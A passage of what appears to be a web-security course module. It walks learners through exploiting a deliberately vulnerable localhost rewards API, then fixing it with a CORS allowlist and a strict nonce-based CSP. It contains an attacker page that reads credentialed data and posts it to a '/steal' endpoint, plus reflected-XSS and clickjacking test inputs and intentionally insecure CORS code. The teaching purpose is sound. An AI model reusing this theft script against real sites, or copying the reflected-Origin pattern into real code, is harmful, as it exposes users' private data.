        url: 'https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy',
        kind: 'docs',
        note: 'Read the definition of an origin, the table of origin comparisons, and the section on cross-origin network access (writes, embeds and reads).',
        minutes: 6,
        verify: true,
      },
      {
        title: 'MDN: Cross-Origin Resource Sharing (CORS)',
        url: 'https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS',
        kind: 'docs',
        note: 'Read simple requests, preflighted requests, and requests with credentials, including why the wildcard is rejected with credentials.',
        minutes: 8,
        verify: true,
      },
      {
        title: 'MDN: Content Security Policy (CSP)',
        url: 'https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP',
        kind: 'docs',
        note: 'Read the overview, the strict CSP section on nonces and strict-dynamic, and testing a policy with report-only.',
        minutes: 8,
        verify: true,
      },
      {
        title: 'web.dev: Mitigate cross-site scripting (XSS) with a strict Content Security Policy',
        url: 'https://web.dev/articles/strict-csp',
        kind: 'article',
        note: "Read why allowlist CSPs are bypassable, the nonce-based and hash-based strict policies, and the refactoring needed for inline event handlers.",
        minutes: 6,
        verify: true,
      },
      {
        title: 'OWASP Cheat Sheet: Clickjacking Defense',
        url: 'https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html',
        kind: 'docs',
        note: 'Skim the frame-ancestors and X-Frame-Options sections.',
        minutes: 2,
        verify: true,
      },
    ],
    exercise: {
      title: 'Steal NearBrew rewards data with a CORS misconfiguration, fix it, then roll out a strict CSP',
      scenario:
        "NearBrew's web rewards page at http://localhost:3000 has an API (`/api/me`) that returns the logged-in user's points, home café and last check-in time. To 'make CORS work' for a local Vite frontend, a teammate made the API reflect whatever Origin it receives, with credentials allowed. The page also reflects a search term unescaped (left in deliberately so CSP has something to stop). An attacker hosts a 'free coffee quiz' at http://localhost:4000. You will exploit the CORS bug, fix it with an allowlist, then add a CSP in report-only mode, fix violations, and enforce it with nonces.",
      setup: [
        'Node 20+ and a Chromium-based browser or Firefox with DevTools. No npm packages.',
        'mkdir nearbrew-browser-sec && cd nearbrew-browser-sec, save `app.mjs` and `evil.mjs` from the starter.',
        'Terminal 1: `node app.mjs` (defaults: CORS_MODE=reflect, CSP_MODE=off). Terminal 2: `node evil.mjs`.',
        'Run everything on localhost only; the app is deliberately vulnerable.',
      ],
      steps: [
        'Open http://localhost:3000/login (it sets an HttpOnly, SameSite=Lax cookie and redirects), then click "Load my rewards" and confirm the JSON appears.',
        'In the same browser open http://localhost:4000. The page shows "Stolen:" with alice\'s data and terminal 2 prints EXFILTRATED. In DevTools Network, inspect the `/api/me` request: note the Cookie header was sent and the response carried `access-control-allow-origin: http://localhost:4000` and `access-control-allow-credentials: true`.',
        'Explain why SameSite=Lax did not help: localhost:3000 and localhost:4000 are different origins but the same site. Write one sentence on what would change if the attacker were on a different registrable domain, and why you still must not rely on that.',
        'Confirm the bug without a browser: `curl -s -i -H "Origin: https://anything.example" -b sid=alice-session localhost:3000/api/me` returns that origin in the allow header. Add `console.log(req.method, url.pathname, origin)` at the top of the request handler for the next step.',
        'Implement the allowlist in `corsHeaders` (exact match against ALLOWED_ORIGINS, no Access-Control-Allow-* headers for unknown origins, `vary: Origin` always). Restart with `CORS_MODE=allowlist node app.mjs` and reload the evil page: it shows "Blocked: TypeError: Failed to fetch" and the console shows a CORS error. Check terminal 1: the request still arrived. CORS blocked the read, not the request.',
        "Preflight: in the DevTools console on http://localhost:4000 run `fetch('http://localhost:3000/api/me', { method: 'PUT', headers: { 'content-type': 'application/json' }, credentials: 'include' })`. In Network you see an OPTIONS request with no allow headers and no PUT. Repeat with curl using `-X OPTIONS -H 'Origin: http://localhost:5173' -H 'Access-Control-Request-Method: PUT'` and compare.",
        "Implement `cspHeaders`: `script-src 'nonce-<nonce>' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; report-uri /csp-report`. Restart with `CORS_MODE=allowlist CSP_MODE=report node app.mjs` and visit http://localhost:3000/?q=%3Cscript%3Ealert(%27xss%27)%3C%2Fscript%3E. The alert still runs (report-only enforces nothing), the console shows a [Report Only] violation, and terminal 1 logs a CSP report. Click \"Inline handler\": it runs and produces another report.",
        'Fix the legitimate violation: delete the `onclick` attribute, give the button an id, and attach the handler with addEventListener inside the existing nonced script. Reload and confirm the only remaining report is from the injected script.',
        'Enforce: restart with `CSP_MODE=enforce`. Reload the XSS URL: no alert, a "Refused to execute inline script" error, and "Load my rewards" still works. View source twice and confirm the nonce changes on every response.',
        'Clickjacking: add `<iframe src="http://localhost:3000/" width="600" height="300"></iframe>` to the evil page and reload it with CSP_MODE=off and then enforce. With frame-ancestors the frame is refused.',
      ],
      starter: [
        {
          language: 'js',
          title: 'app.mjs (starter: reflected CORS, CSP TODO; localhost only)',
          code: `// app.mjs: NearBrew rewards site + API on http://localhost:3000 (deliberately weak; localhost only)
// Run: CORS_MODE=reflect CSP_MODE=off node app.mjs
import http from 'node:http';
import { randomBytes } from 'node:crypto';

const CORS_MODE = process.env.CORS_MODE ?? 'reflect'; // reflect | allowlist
const CSP_MODE = process.env.CSP_MODE ?? 'off';       // off | report | enforce
const ALLOWED_ORIGINS = new Set(['http://localhost:3000', 'http://localhost:5173']);

function corsHeaders(origin) {
  if (!origin) return {};
  if (CORS_MODE === 'reflect') {
    // BUG: "works with every frontend" = every website can read the response with the user's cookies
    return { 'access-control-allow-origin': origin, 'access-control-allow-credentials': 'true' };
  }
  // TODO step 4: exact-match allowlist using ALLOWED_ORIGINS.
  // Unknown origin -> no Access-Control-Allow-* headers at all. Always add \`vary: 'Origin'\`.
  return { 'access-control-allow-origin': origin, 'access-control-allow-credentials': 'true' };
}

function cspHeaders(nonce) {
  // TODO step 6: build a strict policy:
  //   script-src 'nonce-<nonce>' 'strict-dynamic'; object-src 'none'; base-uri 'none';
  //   frame-ancestors 'none'; report-uri /csp-report
  const policy = '';
  if (CSP_MODE === 'report') return { 'content-security-policy-report-only': policy };
  if (CSP_MODE === 'enforce') return { 'content-security-policy': policy };
  return {};
}

const page = (nonce, q) => \`<!doctype html>
<meta charset="utf-8"><title>NearBrew Rewards</title>
<h1>NearBrew Rewards</h1>
<p><a href="/login">Log in as alice</a></p>
<p>You searched for: \${q}</p> <!-- BUG kept on purpose: reflected XSS so CSP has something to stop -->
<button id="load">Load my rewards</button>
<button onclick="alert('inline handler ran')">Inline handler</button>
<pre id="out"></pre>
<script nonce="\${nonce}">
  document.getElementById('load').addEventListener('click', async () => {
    const r = await fetch('/api/me');
    document.getElementById('out').textContent = JSON.stringify(await r.json(), null, 2);
  });
</script>\`;

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://localhost:3000');
  const origin = req.headers.origin;

  if (req.method === 'OPTIONS') {
    // Preflight: only answered for allowed origins
    const h = corsHeaders(origin);
    if (h['access-control-allow-origin']) {
      Object.assign(h, {
        'access-control-allow-methods': 'GET, POST',
        'access-control-allow-headers': 'content-type',
        'access-control-max-age': '600',
      });
    }
    res.writeHead(204, h);
    return res.end();
  }

  if (url.pathname === '/login') {
    res.writeHead(302, { 'set-cookie': 'sid=alice-session; HttpOnly; SameSite=Lax; Path=/', location: '/' });
    return res.end();
  }

  if (url.pathname === '/api/me') {
    const loggedIn = /(?:^|;\\s*)sid=alice-session/.test(req.headers.cookie ?? '');
    res.writeHead(loggedIn ? 200 : 401, { 'content-type': 'application/json', ...corsHeaders(origin) });
    return res.end(JSON.stringify(loggedIn
      ? { email: 'alice@example.com', rewardPoints: 1240, homeCafe: 'Flat White Lab', lastCheckin: '2026-10-16T08:12:00Z' }
      : { error: 'not logged in' }));
  }

  if (url.pathname === '/csp-report' && req.method === 'POST') {
    let body = '';
    for await (const c of req) body += c;
    console.log('CSP report:', body);
    res.writeHead(204);
    return res.end();
  }

  if (url.pathname === '/') {
    const nonce = randomBytes(16).toString('base64'); // fresh per response, never reused
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', ...cspHeaders(nonce) });
    return res.end(page(nonce, url.searchParams.get('q') ?? ''));
  }

  res.writeHead(404);
  res.end();
});

server.listen(3000, () => console.log(\`app on http://localhost:3000 (CORS_MODE=\${CORS_MODE}, CSP_MODE=\${CSP_MODE})\`));`,
        },
        {
          language: 'js',
          title: 'evil.mjs (attacker site on port 4000)',
          code: `// evil.mjs: the attacker's site on http://localhost:4000. Run: node evil.mjs
import http from 'node:http';

const evilPage = \`<!doctype html>
<meta charset="utf-8"><title>Free coffee quiz!</title>
<h1>Win a free flat white</h1>
<pre id="out">loading...</pre>
<script>
  fetch('http://localhost:3000/api/me', { credentials: 'include' })
    .then((r) => r.json())
    .then((data) => {
      document.getElementById('out').textContent = 'Stolen: ' + JSON.stringify(data, null, 2);
      return fetch('/steal', { method: 'POST', body: JSON.stringify(data) });
    })
    .catch((e) => { document.getElementById('out').textContent = 'Blocked: ' + e; });
</script>\`;

http.createServer(async (req, res) => {
  if (req.url === '/steal' && req.method === 'POST') {
    let body = '';
    for await (const c of req) body += c;
    console.log('EXFILTRATED:', body);
    res.writeHead(204);
    return res.end();
  }
  res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
  res.end(evilPage);
}).listen(4000, () => console.log('evil site on http://localhost:4000'));`,
        },
      ],
      expected: [
        'With CORS_MODE=reflect, the evil page displays alice\'s rewardPoints, homeCafe and lastCheckin, and terminal 2 logs EXFILTRATED with the JSON.',
        'With the allowlist, the evil page shows "Blocked: TypeError: Failed to fetch" (Firefox words it as a NetworkError), the response has only `vary: Origin`, and terminal 1 still logs the GET /api/me request.',
        'A non-simple cross-origin request from an unknown origin produces only an OPTIONS request; the PUT is never sent.',
        "In report-only mode, the injected script and inline handler both run and both generate reports; in enforce mode the injected script is refused while the nonced script works.",
        'The nonce in the CSP header and script tag differs on every page load.',
        "With frame-ancestors 'none' enforced, the iframe on the evil page is refused.",
      ],
      hints: [
        "If the evil page shows 'not logged in', you have not visited /login in the same browser profile, or you are using a private window for one of the two pages.",
        "With 'strict-dynamic', 'self' and host sources are ignored by supporting browsers, so every first-party script tag needs the nonce.",
        'Inline event handlers can never carry a nonce; the fix is always to move them into a nonced script or an external file.',
        'Chrome lists CSP violations in the Console and in the Issues panel; Firefox shows them in the Console. Report-only messages are prefixed with [Report Only].',
      ],
      verification: [
        'The evil page can no longer read /api/me with CORS_MODE=allowlist, and curl with an unknown Origin returns no Access-Control-Allow-Origin header.',
        'curl with `Origin: http://localhost:5173` still gets the allow headers and a working preflight.',
        'With CSP_MODE=enforce, the XSS URL produces no alert and a console error, and the legitimate button works.',
        'You can explain, for each header you added, which attack it stops and which it does not.',
      ],
    },
    successChecklist: [
      'Reproduced the credentialed CORS data theft from a second origin.',
      'Fixed CORS with an exact allowlist and Vary: Origin, and observed that the request still reached the server.',
      'Observed a preflight being refused for a non-simple request.',
      'Rolled out CSP report-only, collected reports, fixed the inline handler, then enforced with per-response nonces.',
      "Blocked framing with frame-ancestors 'none'.",
      'Can explain origin vs site and why SameSite did not stop this attack.',
    ],
    questions: [
      {
        question: 'A teammate says: "We have CORS locked down to our frontend origin, so we don\'t need CSRF protection on POST /rewards/redeem." Is that right?',
        answer:
          "No. CORS controls whether a cross-origin page can read a response; it does not stop the browser from sending many cross-origin requests. A form POST or a fetch with a simple content type is sent without a preflight, the browser attaches cookies according to their SameSite setting, and the server processes it, so the redemption happens even though the attacker cannot read the reply. Only non-simple requests are gated by a preflight, and relying on that means relying on every client always using JSON. State-changing endpoints still need CSRF tokens or equivalent checks, plus SameSite cookies and Origin header verification as additional layers.",
      },
      {
        question: "Why is reflecting the request's Origin header together with Access-Control-Allow-Credentials: true dangerous, given that browsers already forbid `*` with credentials?",
        answer:
          "Browsers forbid the wildcard with credentials precisely to stop any website from reading authenticated responses. Reflecting the Origin header recreates that wildcard by hand: whichever site the user is visiting, the API says that site is allowed and permits credentials, so the browser attaches the user's cookies and hands the response body to the attacker's script. In the exercise this exposed points, home café and check-in times to an unrelated page. The fix is an exact allowlist from configuration, no CORS headers for unknown origins, Vary: Origin for caches, and care with suffix checks, regexes and the null origin.",
      },
      {
        question: "Why does a strict CSP use nonces with 'strict-dynamic' instead of listing trusted script hosts, and what usually has to change in an existing app to adopt it?",
        answer:
          "Host allowlists are often bypassable: allowed domains such as large CDNs or API hosts frequently serve JSONP endpoints or libraries that can be abused to run attacker-chosen code, and the lists become long and fragile. A nonce ties trust to a specific script tag in a specific response, which an injected payload cannot know because it is random per response; 'strict-dynamic' then lets those trusted scripts load further scripts so bundlers and tag loaders still work. Adopting it usually means rendering a fresh nonce into every first-party script tag, removing inline event handlers and javascript: URLs in favour of addEventListener, adding object-src 'none' and base-uri 'none', and running in report-only mode until the reports are clean.",
      },
    ],
    explainPrompt:
      'Explain to a frontend teammate who just "fixed" a CORS error by reflecting the Origin header what the same-origin policy and CORS actually protect, why their fix is dangerous, what the correct fix is, and how a strict CSP fits alongside it.',
    rubric: [
      'Defines origin precisely and distinguishes it from site.',
      'States that SOP and CORS govern reading responses, not sending requests, and that CORS is not authentication.',
      'Explains why reflected Origin with credentials equals an open door, and gives the allowlist plus Vary fix.',
      "Describes strict CSP (nonce, 'strict-dynamic', object-src, base-uri) and report-only rollout.",
      'Mentions at least one of frame-ancestors, SameSite subtleties or token storage trade-offs accurately.',
    ],
    referenceExplanation:
      "The browser's same-origin policy says a page from one origin, meaning scheme, host and port, can't read data from another origin. It doesn't stop requests being sent: any site can make your browser send a form or a fetch to our API, with our cookies attached depending on SameSite. What it stops is the other site reading the response. CORS is how our API opts in to letting specific other origins read responses. It protects our users' data from other websites in the browser; it doesn't protect our server, because curl ignores it, and it isn't authentication. When you call the API with credentials, the browser requires the exact origin in Access-Control-Allow-Origin plus Allow-Credentials true, and it deliberately refuses the wildcard. Reflecting whatever Origin arrives rebuilds that wildcard by hand: any page a logged-in user visits can read their points and check-ins. That's exactly what the localhost:4000 demo did, and SameSite didn't save us because different ports on localhost are the same site. The fix is an exact allowlist from config, nothing for unknown origins, and Vary: Origin so caches don't mix responses. Watch out for endsWith checks, sloppy regexes and allowing null. CSP is a separate layer aimed at XSS: we send a fresh random nonce with each page and only scripts carrying it run, with strict-dynamic so our bundle can load its chunks, plus object-src and base-uri locked down and frame-ancestors none against clickjacking. We roll it out report-only first, fix inline onclick handlers, then enforce. Together they mean other sites can't read our data, and injected scripts on our own pages mostly can't run.",
    stretch: {
      title: 'Add Trusted Types and a hash-based CSP for a static page',
      description:
        "Add `require-trusted-types-for 'script'` to the enforced policy, then write a small page that assigns user input to innerHTML and observe the TypeError in a Chromium-based browser. Create a Trusted Types policy that sanitises or rejects input and route the assignment through it. Separately, serve a static HTML file with no server-side nonce and protect its single inline script with a `'sha256-...'` hash source.",
    },
    lightTask:
      'In 30 minutes: run app.mjs and evil.mjs, reproduce the data theft from localhost:4000, implement the exact-match allowlist in corsHeaders, and confirm both in the browser and with curl that an unknown origin can no longer read /api/me.',
    intensiveExtras: [
      'Add Reporting-Endpoints and report-to alongside report-uri, and log both report formats; compare what each browser you have sends.',
      'Write a small unit test suite for your origin check covering suffix tricks, prefix tricks, the null origin, uppercase hosts and an explicit port.',
      'Load a pinned version of a library from a CDN with an SRI integrity attribute, then change one character of the hash and observe the browser refusing it.',
      'Move the app to a two-site setup (localhost:3000 for the app, 127.0.0.1:4000 for the attacker, which are different sites) and observe how SameSite=Lax vs SameSite=None changes what the evil page can do with the reflected CORS bug.',
    ],
    minutes: { learn: 30, practice: 60, explain: 30 },
    competencies: ['security', 'js-ts', 'api-design'],
    depth: 'detailed',
  },
];
